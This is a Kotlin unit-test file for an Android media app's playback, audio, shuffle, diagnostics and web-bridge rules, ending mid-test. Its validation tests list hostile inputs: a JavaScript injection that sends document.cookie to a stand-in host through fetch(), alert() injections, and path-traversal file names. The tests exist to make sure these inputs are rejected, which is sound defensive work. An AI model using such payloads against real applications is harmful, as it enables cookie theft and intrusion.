package io.github.yanutros.plexr

import androidx.media3.common.C
import androidx.media3.common.MimeTypes
import androidx.media3.common.PlaybackException
import org.junit.Assert.assertArrayEquals
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

class SoundTest {
  @Test fun `le volume et le son coupé passent d'un épisode au suivant`() {
    val sound = Sound()
    assertEquals(1f, sound.level, 0f)
    sound.command("volume", "35")
    assertEquals(0.35f, sound.level, 0.001f)
    // Coupé, puis rétabli : le volume choisi revient, pas le maximum.
    sound.command("mute", "1")
    assertEquals(0f, sound.level, 0f)
    assertEquals(0.35f, sound.volume, 0.001f)
    sound.command("mute", "0")
    assertEquals(0.35f, sound.level, 0.001f)
    sound.command("volume", "130")
    assertEquals(1f, sound.level, 0f)
  }
}

/** Règles du lecteur vidéo natif (PlaybackRules.kt), vérifiées sans appareil. */
class StallWatchTest {
  /** Appels toutes les 500 ms, comme le lecteur ; renvoie les évènements, avec l'heure de chacun. */
  private class Run(val watch: StallWatch = StallWatch()) {
    var now = 0L
    val events = mutableListOf<Pair<Long, StallWatch.Event>>()

    fun tick(position: Long, playing: Boolean = true, buffered: Long = position + 10_000) {
      watch.update(now, position, playing, buffered)?.let { events += now to it }
      now += 500
    }

    /** `ms` de lecture figée à `position`. */
    fun frozen(position: Long, ms: Long, playing: Boolean = true, buffered: Long = position + 10_000) {
      repeat((ms / 500).toInt()) { tick(position, playing, buffered) }
    }
  }

  @Test
  fun `une lecture qui avance n'est jamais figée`() {
    val r = Run()
    for (i in 0 until 100) r.tick(position = i * 500L)
    assertTrue(r.events.isEmpty())
    assertFalse(r.watch.stalled)
  }

  @Test
  fun `figée 5 s en lecture avec de l'avance, signalée une seule fois`() {
    val r = Run()
    r.frozen(position = 60_000, ms = 20_000)
    assertEquals(listOf(5_000L to StallWatch.Stalled(at = 60_000, frozenMs = 5_000)), r.events)
    assertTrue(r.watch.stalled)
  }

  @Test
  fun `pas avant 5 s`() {
    val r = Run()
    r.frozen(position = 60_000, ms = 5_000)
    assertTrue(r.events.isEmpty())
  }

  @Test
  fun `de petits écarts de position (300 ms au plus) comptent comme immobiles`() {
    val r = Run()
    for (i in 0 until 12) r.tick(position = 60_000 + (i % 2) * 300L)
    assertEquals(1, r.events.size)
    assertTrue(r.events[0].second is StallWatch.Stalled)
  }

  @Test
  fun `en pause, le temps ne compte pas, et la reprise repart de zéro`() {
    val r = Run()
    r.frozen(position = 60_000, ms = 30_000, playing = false)
    assertTrue(r.events.isEmpty())
    // Lecture relancée mais toujours immobile : 5 s comptées depuis la fin de la pause.
    r.frozen(position = 60_000, ms = 4_500)
    assertTrue(r.events.isEmpty())
    r.tick(position = 60_000)
    assertEquals(1, r.events.size)
  }

  @Test
  fun `une coupure réseau (moins de 2 s d'avance) n'est pas un blocage`() {
    val r = Run()
    r.frozen(position = 60_000, ms = 30_000, buffered = 61_500)
    assertTrue(r.events.isEmpty())
  }

  @Test
  fun `un petit pas en avant après le blocage, la lecture a repris`() {
    val r = Run()
    r.frozen(position = 60_000, ms = 8_000)
    r.tick(position = 60_500)
    // Figée de 0 à 8 s.
    assertEquals(8_000L to StallWatch.Resumed(at = 60_500, frozenMs = 8_000), r.events.last())
    assertFalse(r.watch.stalled)
  }

  @Test
  fun `un grand écart après le blocage est un saut, de nouveau surveillé`() {
    val r = Run()
    r.frozen(position = 60_000, ms = 6_000)
    r.tick(position = 70_000)
    assertEquals(StallWatch.Jumped(at = 70_000), r.events.last().second)
    assertFalse(r.watch.stalled)
    // Toujours figée après le saut : nouveau blocage 5 s plus tard.
    r.frozen(position = 70_000, ms = 5_500)
    assertEquals(StallWatch.Stalled(at = 70_000, frozenMs = 5_000), r.events.last().second)
  }

  @Test
  fun `un retour en arrière pendant le blocage est un saut`() {
    val r = Run()
    r.frozen(position = 60_000, ms = 6_000)
    r.tick(position = 50_000)
    assertEquals(StallWatch.Jumped(at = 50_000), r.events.last().second)
  }

  @Test
  fun `après une relance, la surveillance repart de zéro`() {
    val r = Run()
    r.frozen(position = 60_000, ms = 6_000)
    r.watch.reset()
    assertFalse(r.watch.stalled)
    r.frozen(position = 60_000, ms = 5_000)
    assertEquals(1, r.events.size)
    r.tick(position = 60_000)
    assertEquals(2, r.events.size)
  }
}

class PlaybackRulesTest {
  @Test
  fun sousTitresALaHauteurEtALaTailleChoisies() {
    // En bas : le sous-titre garde sa propre place (l'indication « en haut » d'une réplique, par exemple).
    assertNull(subtitleLine("bottom"))
    assertNull(subtitleLine("inconnu"))
    // En haut, le haut du texte est posé près du bord ; au milieu, c'est son centre qui l'est.
    assertEquals(0.06f to 0, subtitleLine("top"))
    assertEquals(0.5f to 1, subtitleLine("center"))
    assertEquals(1f, subtitleScale(100))
    assertEquals(1.5f, subtitleScale(150))
    assertEquals(0.5f, subtitleScale(3))
    assertEquals(2f, subtitleScale(900))
  }

  @Test
  fun `son envoyé tel quel, seulement en automatique, sans décodeur son ouvert ici`() {
    // Le cas du Dolby qui cale sur certaines TV : réglage automatique, aucun décodeur son, format connu.
    assertTrue(soundSentAsIs(passthroughOn = true, audioDecoded = false, audioMime = MimeTypes.AUDIO_AC3))
    assertFalse(soundSentAsIs(passthroughOn = true, audioDecoded = true, audioMime = MimeTypes.AUDIO_AC3))
    assertFalse(soundSentAsIs(passthroughOn = false, audioDecoded = false, audioMime = MimeTypes.AUDIO_AC3))
    assertFalse(soundSentAsIs(passthroughOn = true, audioDecoded = false, audioMime = null))
  }

  /** Taille arrondie au pixel près : le calcul passe par des nombres à virgule. */
  private fun assertSize(w: Int, h: Int, actual: Pair<Int, Int>?) {
    val (aw, ah) = actual ?: throw AssertionError("aucune taille")
    assertTrue("largeur $aw au lieu de $w", kotlin.math.abs(aw - w) <= 1)
    assertTrue("hauteur $ah au lieu de $h", kotlin.math.abs(ah - h) <= 1)
  }

  @Test
  fun `l'image garde son format, centrée dans l'écran`() {
    // 16:9 sur un écran 16:9 : tout l'écran.
    assertSize(1920, 1080, fitVideo(3840, 2160, 1f, 1920, 1080))
    // Film en 2.39:1 : bandes noires en haut et en bas.
    assertSize(1920, 803, fitVideo(1920, 803, 1f, 1920, 1080))
    assertSize(1920, 960, fitVideo(2048, 1024, 1f, 1920, 1080))
    // 4:3 : bandes noires sur les côtés.
    assertSize(1440, 1080, fitVideo(1024, 768, 1f, 1920, 1080))
    // Pixels rectangulaires (DVD 16:9, 720 × 576) : le format affiché compte, pas celui des pixels stockés.
    assertSize(1920, 1080, fitVideo(720, 576, 64f / 45f, 1920, 1080))
    // Téléphone en portrait : la largeur commande.
    assertSize(1080, 607, fitVideo(1920, 1080, 1f, 1080, 2400))
  }

  @Test
  fun `pas de taille tant que l'image ou l'écran n'en ont pas`() {
    assertNull(fitVideo(0, 0, 1f, 1920, 1080))
    assertNull(fitVideo(1920, 1080, 1f, 0, 0))
  }

  @Test
  fun `type des sous-titres externes d'après le codec`() {
    assertEquals(MimeTypes.TEXT_SSA, subtitleMime("ass"))
    assertEquals(MimeTypes.TEXT_SSA, subtitleMime("SSA"))
    assertEquals(MimeTypes.TEXT_VTT, subtitleMime("webvtt"))
    assertEquals(MimeTypes.TEXT_VTT, subtitleMime("vtt"))
    assertEquals(MimeTypes.APPLICATION_TTML, subtitleMime("dfxp"))
    assertEquals(MimeTypes.APPLICATION_SUBRIP, subtitleMime("srt"))
    assertEquals(MimeTypes.APPLICATION_SUBRIP, subtitleMime(""))
  }

  @Test
  fun `un fichier que le serveur ne donne plus est rouvert`() {
    assertTrue(isNetworkError(PlaybackException.ERROR_CODE_IO_BAD_HTTP_STATUS))
    assertTrue(isNetworkError(PlaybackException.ERROR_CODE_IO_NETWORK_CONNECTION_FAILED))
    assertTrue(isNetworkError(PlaybackException.ERROR_CODE_IO_NETWORK_CONNECTION_TIMEOUT))
    assertFalse(isNetworkError(PlaybackException.ERROR_CODE_DECODING_FAILED))
    assertFalse(isNetworkError(PlaybackException.ERROR_CODE_PARSING_CONTAINER_MALFORMED))
    assertFalse(isNetworkError(PlaybackException.ERROR_CODE_UNSPECIFIED))
  }

  @Test
  fun `seules les erreurs de décodage demandent la conversion`() {
    assertTrue(isDecodingError(PlaybackException.ERROR_CODE_DECODER_INIT_FAILED))
    assertTrue(isDecodingError(PlaybackException.ERROR_CODE_DECODING_FORMAT_UNSUPPORTED))
    assertTrue(isDecodingError(PlaybackException.ERROR_CODE_PARSING_CONTAINER_UNSUPPORTED))
    assertFalse(isDecodingError(PlaybackException.ERROR_CODE_IO_NETWORK_CONNECTION_FAILED))
    assertFalse(isDecodingError(PlaybackException.ERROR_CODE_PARSING_CONTAINER_MALFORMED))
    assertFalse(isDecodingError(PlaybackException.ERROR_CODE_UNSPECIFIED))
  }

  @Test
  fun `pistes numérotées comme dans mpv`() {
    assertEquals(TrackChoice.Off, TrackChoice.parse("no"))
    assertEquals(TrackChoice.At(0), TrackChoice.parse("1"))
    assertEquals(TrackChoice.At(2), TrackChoice.parse("3"))
    assertNull(TrackChoice.parse("0"))
    assertNull(TrackChoice.parse("-1"))
    assertNull(TrackChoice.parse("auto"))
    assertNull(TrackChoice.parse(""))
  }
}

class AudioMemoryTest {
  private val dolby = listOf(C.ENCODING_AC3, C.ENCODING_E_AC3)
  private val saved = dolby.joinToString(",")

  private fun choose(
    live: List<Int> = emptyList(),
    sinceBootMs: Long = 30_000,
    build: String = "systeme-1",
    savedBuild: String? = "systeme-1",
    savedEncodings: String? = saved,
  ) = AudioMemory.choose(live, liveChannels = 8, sinceBootMs, build, savedBuild, savedEncodings, savedChannels = 6)

  @Test
  fun `une vraie réponse de la sortie audio est gardée, et fait foi`() {
    assertEquals(AudioMemory.Remember(dolby, 8), choose(live = dolby))
    // Même juste après le démarrage, et même différente de celle gardée (barre de son changée).
    assertEquals(AudioMemory.Remember(listOf(C.ENCODING_DTS), 8), choose(live = listOf(C.ENCODING_DTS), sinceBootMs = 1_000))
  }

  @Test
  fun `réponse vide juste après le démarrage, la dernière valable est reprise`() {
    val choice = choose()
    assertTrue(choice is AudioMemory.Saved)
    choice as AudioMemory.Saved
    // Le son décodé ici reste possible (PCM), en plus des formats gardés.
    assertArrayEquals(intArrayOf(C.ENCODING_PCM_16BIT, C.ENCODING_AC3, C.ENCODING_E_AC3), choice.encodings)
    assertEquals(6, choice.channels)
    // Jusqu'à la fin de la fenêtre comprise.
    assertTrue(choose(sinceBootMs = AudioMemory.BOOT_WINDOW_MS) is AudioMemory.Saved)
  }

  @Test
  fun `réponse vide longtemps après le démarrage, elle fait foi`() {
    assertEquals(AudioMemory.Live, choose(sinceBootMs = AudioMemory.BOOT_WINDOW_MS + 1))
  }

  @Test
  fun `une mise à jour du système efface la mémoire`() {
    assertEquals(AudioMemory.Live, choose(build = "systeme-2"))
  }

  @Test
  fun `rien de gardé, la réponse du moment fait foi`() {
    assertEquals(AudioMemory.Live, choose(savedBuild = null, savedEncodings = null))
    assertEquals(AudioMemory.Live, choose(savedEncodings = null))
    assertEquals(AudioMemory.Live, choose(savedEncodings = ""))
  }
}

/** Commandes du service de musique : rien d'autre que les commandes de lecture ne part vers la page. */
class MediaActionsTest {
  @Test
  fun `les commandes de lecture passent`() {
    for (action in listOf("play", "pause", "next", "previous", "stop", "shuffle", "seek:0", "seek:93500")) {
      assertEquals(action, MediaActions.valid(action))
    }
    assertEquals("window.__plexrMedia && window.__plexrMedia('seek:93500')", MediaActions.script("seek:93500"))
  }

  @Test
  fun `une action forgée par une autre application est ignorée`() {
    val forged = listOf(
      "');fetch('https://exemple.invalid/'+document.cookie);('",
      "play');alert(1);('",
      "seek:abc",
      "seek:-5",
      "seek:1;alert(1)",
      "seek:99999999999999999999",
      "PLAY",
      "android.intent.action.MAIN",
      "",
    )
    for (action in forged) {
      assertNull(action, MediaActions.valid(action))
      assertNull(action, MediaActions.script(action))
    }
    assertNull(MediaActions.valid(null))
  }
}

/** Bouton « aléatoire » de la voiture. */
class ShuffleOrderTest {
  private val random get() = kotlin.random.Random(7)

  @Test
  fun `seuls les morceaux à venir sont mélangés, sans en perdre`() {
    val order = ShuffleOrder.on(20, 4, random)
    assertEquals(listOf(0, 1, 2, 3, 4), order.take(5))
    assertEquals((5 until 20).toList(), order.drop(5).sorted())
    assertFalse((5 until 20).toList() == order.drop(5))
  }

  @Test
  fun `coupé, l'ordre d'origine revient pour la suite`() {
    // Mélangée au deuxième morceau, puis deux morceaux écoutés avant de couper.
    val origin = ShuffleOrder.on(12, 1, random)
    val back = ShuffleOrder.off(origin, 3).map { origin[it] }
    assertEquals(origin.take(4), back.take(4))
    assertEquals(back.drop(4).sorted(), back.drop(4))
    assertEquals((0 until 12).toList(), back.sorted())
  }

  @Test
  fun `sur le dernier morceau, ou seul, rien ne bouge`() {
    assertEquals(listOf(0, 1, 2), ShuffleOrder.on(3, 2, random))
    assertEquals(listOf(0), ShuffleOrder.on(1, 0, random))
    assertEquals(listOf(0, 1, 2), ShuffleOrder.off(listOf(0, 2, 1), 2))
  }
}

/** Applications qui peuvent faire jouer la bibliothèque par le service de musique. */
class TrustedClientTest {
  private val allowed = listOf("com.google.android.projection.gearhead")
  private fun trusted(client: String?, uid: Int = 10123) = MediaActions.trusted(client, "io.github.yanutros.plexr", allowed, uid, 1000)

  @Test
  fun `Maku, Android Auto et le système sont reconnus`() {
    assertTrue(trusted("io.github.yanutros.plexr"))
    assertTrue(trusted("com.google.android.projection.gearhead"))
    assertTrue(trusted("android", uid = 1000))
  }

  @Test
  fun `une autre application ne fait rien jouer`() {
    assertFalse(trusted("com.exemple.autre"))
    assertFalse(trusted("io.github.yanutros.plexr.faux"))
    assertFalse(trusted(null))
    assertFalse(trusted(""))
  }
}

/** Ce que la page (ou une page d'un autre site affichée dans Maku) peut demander à l'appareil. */
class BridgeRulesTest {
  @Test
  fun `le nom d'une image partagée n'est jamais un chemin`() {
    assertEquals("maku-invitation", BridgeRules.shareName("maku-invitation"))
    for (name in listOf("../../files/x", "a/b", "a\\b", "..", "", "nom avec espace", "x".repeat(41), null)) {
      assertEquals(name, "maku", BridgeRules.shareName(name))
    }
  }

  @Test
  fun `seule une mise à jour téléchargée par Maku s'installe`() {
    val cache = java.io.File(System.getProperty("java.io.tmpdir"), "maku-test-cache-" + System.nanoTime())
    val updates = java.io.File(cache, "updates").apply { mkdirs() }
    try {
      assertTrue(BridgeRules.isUpdateApk(java.io.File(updates, "Maku_0.31.0_android.apk").path, cache))
      // Ailleurs dans le cache, hors du cache, en remontant d'un dossier, ou un autre type de fichier.
      assertFalse(BridgeRules.isUpdateApk(java.io.File(cache, "autre.apk").path, cache))
      assertFalse(BridgeRules.isUpdateApk(java.io.File(updates, "../autre.apk").path, cache))
      assertFalse(BridgeRules.isUpdateApk(java.io.File(updates, "sous/dossier.apk").path, cache))
      assertFalse(BridgeRules.isUpdateApk(java.io.File(System.getProperty("java.io.tmpdir"), "telecharge.apk").path, cache))
      assertFalse(BridgeRules.isUpdateApk(java.io.File(updates, "Maku.txt").path, cache))
      assertFalse(BridgeRules.isUpdateApk("", cache))
      assertFalse(BridgeRules.isUpdateApk(null, cache))
    } finally {
      cache.deleteRecursively()
    }
  }
}

/** Journal de diagnostic : rien de personnel n'y est écrit. */
class DiagCleanTest {
  private fun clean(text: String) = DiagClean.clean(text, listOf("monserveur.exemple"))

  @Test
  fun `adresses de serveur masquées, chemin gardé`() {
    assertEquals("Lecture de <serveur>/video/:/transcode/universal/start.m3u8", clean("Lecture de https://monserveur.exemple:32400/video/:/transcode/universal/start.m3u8?X-Plex-Token=abc123&session=9"))
    assertEquals("Unable to resolve host <serveur>", clean("Unable to resolve host monserveur.exemple"))
    assertEquals("Fichier <fichier> introuvable", clean("Fichier file:///data/user/0/app/files/offline/Un%20film.mkv introuvable"))
  }

  @Test
  fun `jetons masqués sous toutes leurs formes`() {
    for (line in listOf("api_key=abc123SECRET", "ApiKey=abc123SECRET", "X-Plex-Token=abc123SECRET&x=1", "X-Plex-Token: abc123SECRET", "{\"AccessToken\":\"abc123SECRET\"}", "Authorization: abc123SECRET", "X-Emby-Token : 'abc123SECRET'")) {
      assertFalse(line, clean(line).contains("abc123SECRET"))
    }
  }

  @Test
  fun `adresses IP et identifiants masqués`() {
    assertEquals("Failed to connect to /<ip>:8096", clean("Failed to connect to /192.168.1.10:8096"))
    for (ip in listOf("2a01:e0a:1b2:c3d0:1234:5678:9abc:def0", "fe80::1c2d:3e4f:5a6b:7c8d", "2001:db8::1")) {
      val line = clean("Failed to connect to /$ip (port 8096)")
      assertFalse(line, line.contains(ip.take(9)))
      assertTrue(line, line.contains("<ip>"))
    }
    // Identifiant Jellyfin (32), UUID avec tirets, identifiant de machine Plex (40).
    for (id in listOf("0123456789abcdef0123456789abcdef", "01234567-89ab-cdef-0123-456789abcdef", "0123456789abcdef0123456789abcdef01234567")) {
      assertEquals("utilisateur <id> connecté", clean("utilisateur $id connecté"))
    }
  }

  @Test
  fun `ce qui n'est pas personnel reste lisible`() {
    // Une heure, une durée, une taille d'image ou un code d'erreur ne sont pas des adresses.
    for (line in listOf("Lecture commencée à 20:12:34", "position 1:02:03 sur 2:15:00", "image 3840x2160 à 23.976 i/s", "erreur 0x80000003", "décodeur c2.android.hevc.decoder", "Retour (item, sélection page : button.play) : page précédente")) {
      assertEquals(line, clean(line))
    }
  }
}

/** L'écran pendant une vidéo, et la mémoire tampon du lecteur. */
class ScreenAndBufferTest {
  @Test
  fun `l'écran reste allumé pendant la lecture et le chargement, pas en pause ni à la fin`() {
    assertTrue(keepsScreenOn(true, androidx.media3.common.Player.STATE_READY))
    assertTrue(keepsScreenOn(true, androidx.media3.common.Player.STATE_BUFFERING))
    // En pause : l'économiseur d'écran du téléviseur peut démarrer, le téléphone peut s'éteindre.
    assertFalse(keepsScreenOn(false, androidx.media3.common.Player.STATE_READY))
    assertFalse(keepsScreenOn(false, androidx.media3.common.Player.STATE_BUFFERING))
    assertFalse(keepsScreenOn(true, androidx.media3.common.Player.STATE_ENDED))
    assertFalse(keepsScreenOn(true, androidx.media3.common.Player.STATE_IDLE))
  }

  @Test
  fun `la mémoire tampon suit la mémoire accordée à Maku`() {
    val mb = { memoryClass: Int -> videoBufferBytes(memoryClass) / (1024 * 1024) }
    // Téléviseur à 192 Mo : moins de la moitié, au lieu des 144 Mo du réglage par défaut.
    assertEquals(86, mb(192))
    assertEquals(115, mb(256))
    // Beaucoup de mémoire : le réglage par défaut, jamais plus.
    assertEquals(DEFAULT_VIDEO_BUFFER_MB, mb(384))
    assertEquals(DEFAULT_VIDEO_BUFFER_MB, mb(512))
    // Très peu de mémoire : un minimum, pour ne pas hacher la lecture.
    assertEquals(MIN_VIDEO_BUFFER_MB, mb(48))
    assertEquals(57, mb(128))
    for (memoryClass in listOf(64, 96, 128, 192, 256, 320)) assertTrue("$memoryClass", mb(memoryClass) <= memoryClass / 2)
  }
}

class BridgeGateTest {
  private val page = "0123456789abcdef0123456789abcdef"
  private val other = "ffffffffffffffffffffffffffffffff"

  @Test
  fun `rien ne passe avant que la page se soit présentée`() {
    val gate = BridgeGate()
    for (key in listOf(page, "", null)) assertFalse(gate.allows(key))
  }

  @Test
  fun `la première clé est retenue, et aucune autre ensuite`() {
    val gate = BridgeGate()
    assertTrue(gate.claim(page))
    assertTrue(gate.allows(page))
    // Un cadre (la bande-annonce d'un autre site) se présente après la page : sa clé n'est ni retenue ni acceptée.
    assertFalse(gate.claim(other))
    assertFalse(gate.allows(other))
    assertTrue(gate.allows(page))
    // Sans clé, avec une clé vide ou presque juste : refusé.
    for (key in listOf(null, "", page.dropLast(1), page + "0", page.uppercase())) assertFalse(key, gate.allows(key))
    // La page rechargée présente de nouveau sa clé : toujours la sienne.
    assertTrue(gate.claim(page))
  }

  @Test
  fun `une clé mal formée n'est pas retenue`() {
    val gate = BridgeGate()
    for (key in listOf(null, "", "court", "x".repeat(32), page.uppercase(), "0".repeat(31), "0".repeat(65))) {
      assertFalse(key, gate.claim(key))
      assertFalse(key, gate.allows(key))
    }
    // La place est toujours libre pour la page.
    assertTrue(gate.claim(page))
    assertTrue(gate.allows(page))
  }
}

/** Maku qui ne répond plus (HangWatch) : un appel par seconde, comme le fil de surveillance. */
class HangWatchTest {
  private class Run(val watch: HangWatch = HangWatch()) {
    var now = 0L
    /** La tâche confiée a-t-elle été traitée ? Le fil surveillé la traite s'il répond. */
    var answered = false
    var asks = 0
    val events = mutableListOf<Pair<Long, HangWatch.Event>>()

    fun second(responsive: Boolean, step: Long = 1_000) {
      val s = watch.check(now, answered)
      s.event?.let { events += now to it }
      if (s.ask) {
        asks++
        answered = false
      }
      if (responsive) answered = true
      now += step
    }
  }

  @Test
  fun `un fil qui répond ne signale rien`() {
    val r = Run()
    repeat(60) { r.second(responsive = true) }
    assertTrue(r.events.isEmpty())
    // Une nouvelle tâche à chaque réponse.
    assertEquals(60, r.asks)
  }

  @Test
  fun `bloqué 5 s, signalé une seule fois, puis la reprise avec sa durée`() {
    val r = Run()
    repeat(3) { r.second(responsive = true) }
    repeat(20) { r.second(responsive = false) }
    repeat(3) { r.second(responsive = true) }
    // Sans réponse depuis 3 s ; la réponse donnée à 23 s se voit à l'appel suivant.
    assertEquals(listOf(8_000L to HangWatch.Hung(5_000), 24_000L to HangWatch.Recovered(21_000)), r.events)
  }

  @Test
  fun `4 s sans réponse, pas un blocage`() {
    val r = Run()
    r.second(responsive = true)
    repeat(4) { r.second(responsive = false) }
    repeat(5) { r.second(responsive = true) }
    assertTrue(r.events.isEmpty())
  }

  @Test
  fun `application suspendue (TV en veille), l'attente repart de zéro`() {
    val r = Run()
    r.second(responsive = true)
    // Toute l'application gelée une heure : le fil surveillé n'a pas pu répondre, le surveillant non plus.
    r.second(responsive = false, step = 3_600_000)
    // Au réveil, le fil répond dans les secondes qui suivent.
    r.second(responsive = false)
    repeat(3) { r.second(responsive = true) }
    assertTrue(r.events.isEmpty())
  }

  @Test
  fun `bloqué après le réveil, signalé 5 s après le réveil`() {
    val r = Run()
    r.second(responsive = true)
    r.second(responsive = false, step = 3_600_000)
    repeat(10) { r.second(responsive = false) }
    // Réveil à 3 601 s : 5 s plus tard.
    assertEquals(listOf(3_606_000L to HangWatch.Hung(5_000)), r.events)
  }
}

/** Ordre des décodeurs vidéo (softwareFirst). */
class SoftwareFirstTest {
  private data class Codec(val name: String, val software: Boolean)

  private val mtk = Codec("c2.mtk.mpeg4.decoder", false)
  private val mtk2 = Codec("c2.mtk.mpeg4.decoder.secure", false)
  private val android = Codec("c2.android.mpeg4.decoder", true)

  @Test
  fun `MPEG-4 Part 2, le décodeur logiciel d'abord, celui de la puce en secours`() {
    assertEquals(listOf(android, mtk, mtk2), softwareFirst(MimeTypes.VIDEO_MP4V, listOf(mtk, android, mtk2)) { it.software })
  }

  @Test
  fun `MPEG-4 Part 2 sans décodeur logiciel, la puce comme avant`() {
    assertEquals(listOf(mtk, mtk2), softwareFirst(MimeTypes.VIDEO_MP4V, listOf(mtk, mtk2)) { it.software })
  }

  @Test
  fun `les autres formats gardent l'ordre d'Android`() {
    val hevc = listOf(Codec("c2.mtk.hevc.decoder", false), Codec("c2.android.hevc.decoder", true))
    for (mime in listOf(MimeTypes.VIDEO_H265, MimeTypes.VIDEO_H264, MimeTypes.VIDEO_DOLBY_VISION, MimeTypes.AUDIO_AC3, null)) {
      assertEquals(hevc, softwareFirst(mime, hevc) { it.software })
    }
  }
}

/** Mémoire de l'appareil qui s'effondre pendant une vidéo (MemoryGuard), relevée toutes les 5 s. */
class MemoryGuardTest {
  /** Relevés à partir de 30 s après l'ouverture (fin de la mise en route), un toutes les 5 s. */
  private fun run(free: List<Long>, own: (Int) -> Long = { 60 }): List<Pair<Long, MemoryGuard.Collapse>> {
    val g = MemoryGuard()
    g.reset(0)
    return free.mapIndexedNotNull { i, f ->
      val now = 30_000L + i * 5_000L
      g.update(now, f, own(i))?.let { now to it }
    }
  }

  @Test
  fun `la chute du téléviseur MediaTek est signalée sous 200 Mo, une seule fois`() {
    // 626 → 164 Mo en une minute, Maku stable : relevés toutes les 5 s, puis la chute continue.
    val free = listOf(626L, 590, 550, 510, 470, 430, 412, 370, 330, 290, 250, 210, 180, 164, 150, 140)
    val events = run(free)
    assertEquals(1, events.size)
    val (at, c) = events[0]
    assertEquals(90_000L, at)
    assertEquals(MemoryGuard.Collapse(freeMb = 180, droppedMb = 446, overMs = 60_000, ownGrowthMb = 0), c)
  }

  @Test
  fun `peu de mémoire libre mais stable, rien`() {
    assertTrue(run(List(40) { 150L }).isEmpty())
  }

  @Test
  fun `une chute lente, sur plusieurs minutes, rien`() {
    // 400 → 150 Mo en 5 minutes : jamais 200 Mo de moins en une minute.
    assertTrue(run(List(61) { 400L - it * 250 / 60 }).isEmpty())
  }

  @Test
  fun `Maku qui grossit lui-même, rien (ce n'est pas un décodeur du système)`() {
    val free = listOf(500L, 450, 400, 350, 300, 250, 200, 150, 120)
    assertTrue(run(free) { i -> 60L + i * 40 }.isEmpty())
  }

  @Test
  fun `la mise en route du décodeur est ignorée`() {
    val g = MemoryGuard()
    g.reset(0)
    // Ouverture d'un film 4K : 300 Mo réservés d'un coup dans les 30 premières secondes.
    assertNull(g.update(5_000, 450, 60))
    assertNull(g.update(10_000, 150, 60))
    assertNull(g.update(25_000, 140, 60))
    // Ensuite, stable : rien.
    for (t in 30_000L..120_000L step 5_000L) assertNull(g.update(t, 140, 60))
  }

  @Test
  fun `nouvelle lecture, la surveillance repart`() {
    val g = MemoryGuard()
    g.reset(0)
    for ((i, f) in listOf(600L, 400, 190).withIndex()) g.update(30_000L + i * 20_000L, f, 60)
    g.reset(100_000)
    assertNull(g.update(135_000, 600, 60))
    assertNull(g.update(155_000, 400, 60))
    assertTrue(g.update(175_000, 190, 60) != null)
  }
}

/** Icône du lanceur aux couleurs du thème. */
class IconRulesTest {
  private fun changes(theme: String, vararg on: String) = IconRules.changes(theme) { it in on }

  @Test
  fun `la nouvelle entrée d'abord, puis l'ancienne`() {
    assertEquals(listOf("rouge" to true, "jaune" to false), changes("rouge", "jaune"))
    assertEquals(listOf("jaune" to true, "violet" to false), changes("jaune", "violet"))
  }

  @Test
  fun `rien à changer quand l'icône est déjà la bonne, ni pour une couleur inconnue`() {
    assertEquals(emptyList<Pair<String, Boolean>>(), changes("vert", "vert"))
    assertEquals(emptyList<Pair<String, Boolean>>(), changes("rose", "jaune"))
  }

  @Test
  fun `deux entrées restées actives, une seule est gardée`() {
    assertEquals(listOf("jaune" to false), changes("rouge", "jaune", "rouge"))
  }

  @Test
  fun `pas pendant une musique, une vidéo, une recréation ou une mise à jour`() {
    assertTrue(IconRules.mayApply(music = false, video = false, recreating = false, installing = false))
    assertFalse(IconRules.mayApply(music = true, video = false, recreating = false, installing = false))
    assertFalse(IconRules.mayApply(music = false, video = true, recreating = false, installing = false))
    assertFalse(IconRules.mayApply(music = false, video = false, recreating = true, installing = false))
    assertFalse(IconRules.mayApply(music = false, video = false, recreating = false, installing = true))
  }
}

/** L'appareil tel que Maku se présente aux serveurs. */
class DeviceRulesTest {
  @Test
  fun `téléviseur, tablette ou téléphone`() {
    assertEquals("Fire TV|AFTKA|11", DeviceRules.describe(true, 540, "Amazon", "AFTKA", "11"))
    assertEquals("Android TV|NVIDIA SHIELD Android TV|11", DeviceRules.describe(true, 540, "NVIDIA", "SHIELD Android TV", "11"))
    assertEquals("Android tablet|Amazon KFTRWI|11", DeviceRules.describe(false, 600, "Amazon", "KFTRWI", "11"))
    assertEquals("Android phone|Samsung SM-S918B|11", DeviceRules.describe(false, 599, "samsung", "SM-S918B", "11"))
  }

  @Test
  fun `la marque n'est pas répétée`() {
    assertEquals("Android phone|OnePlus KB2003|11", DeviceRules.describe(false, 411, "OnePlus", "OnePlus KB2003", "11"))
    assertEquals("Android phone|Nothing A063|11", DeviceRules.describe(false, 411, "", "Nothing A063", "11"))
  }
}

/** Android Auto dans le journal de diagnostic : ce qui s'y écrit ne dit rien du serveur. */
class AutoTraceTest {
  @Test fun `une adresse est décrite par son genre, sans nom ni numéro`() {
    assertEquals("https · plex.direct · privée (10.x) · port 32400", AutoTrace.address("https://10-0-0-2.0123456789abcdef0123456789abcdef.plex.direct:32400"))
    assertEquals("https · plex.direct · publique · port 12345", AutoTrace.address("https://203-0-113-7.0123456789abcdef0123456789abcdef.plex.direct:12345"))
    assertEquals("http · privée (192.168) · port 32400", AutoTrace.address("http://192.168.1.20:32400"))
    assertEquals("http · privée (172.16-31) · port 32400", AutoTrace.address("http://172.20.0.3:32400/"))
    assertEquals("http · publique · port 32400", AutoTrace.address("http://172.32.0.3:32400"))
    assertEquals("http · privée (100.64-127, VPN ou opérateur) · port 8096", AutoTrace.address("http://100.100.1.2:8096"))
    assertEquals("http · publique · port 8096", AutoTrace.address("http://100.128.1.2:8096"))
    assertEquals("http · cet appareil · port 8096", AutoTrace.address("http://127.0.0.1:8096"))
    assertEquals("https · nom de domaine", AutoTrace.address("https://musique.exemple.org/jellyfin"))
    assertEquals("https · plex.direct · nom de domaine · port 8443", AutoTrace.address("https://relais.plex.direct:8443"))
    assertEquals("http · IPv6 · port 32400", AutoTrace.address("http://[2001:db8::1]:32400"))
    assertEquals("adresse illisible", AutoTrace.address("serveur"))
  }

  @Test fun `une adresse essayée dit son rôle, sa réponse, sa durée`() {
    assertEquals("Android Auto : adresse locale · http · privée (10.x) · port 32400 : ne répond pas en 3004 ms", AutoTrace.probe("locale", "http://10.0.0.2:32400", false, 3004))
    assertEquals("Android Auto : adresse distante · https · nom de domaine : répond en 180 ms", AutoTrace.probe("distante", "https://musique.exemple.org", true, 180))
  }

  @Test fun `une liste dit son genre, sans le numéro du titre`() {
